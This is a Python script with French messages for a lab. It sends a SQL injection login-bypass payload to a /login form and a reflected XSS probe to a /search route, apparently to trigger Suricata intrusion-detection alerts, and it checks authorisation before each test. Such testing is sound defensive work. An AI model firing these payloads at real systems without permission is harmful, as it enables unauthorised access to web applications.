"""Tests de securite Web SQLi et XSS dans le laboratoire."""

import requests
from config import TARGET, WEB_PORT, assert_authorized


def sqli_login(target):
    assert_authorized(target)

    base = f"http://{target}:{WEB_PORT}"

    print("[sqli] Test du formulaire /login...")

    payload = {
        "username": "admin' OR '1'='1",
        "password": "x"
    }

    try:
        response = requests.post(
            f"{base}/login",
            data=payload,
            timeout=5
        )
        print(f"[sqli] Code HTTP : {response.status_code}")
        print("[sqli] Requete envoyee. Verifier les alertes Suricata.")

    except requests.RequestException as e:
        print(f"[sqli] Erreur : {e}")


def xss_search(target):
    assert_authorized(target)

    base = f"http://{target}:{WEB_PORT}"
    payload = "<script>alert(1)</script>"

    print("[xss] Test de la route /search...")

    try:
        response = requests.get(
            f"{base}/search",
            params={"q": payload},
            timeout=5
        )

        print(f"[xss] Code HTTP : {response.status_code}")

        if payload in response.text:
            print("[xss] Attention : le contenu semble reflechi dans la reponse.")
        else:
            print("[xss] Le contenu exact n'est pas present dans la reponse.")

    except requests.RequestException as e:
        print(f"[xss] Erreur : {e}")


if __name__ == "__main__":
    sqli_login(TARGET)
    print("-" * 40)
    xss_search(TARGET)
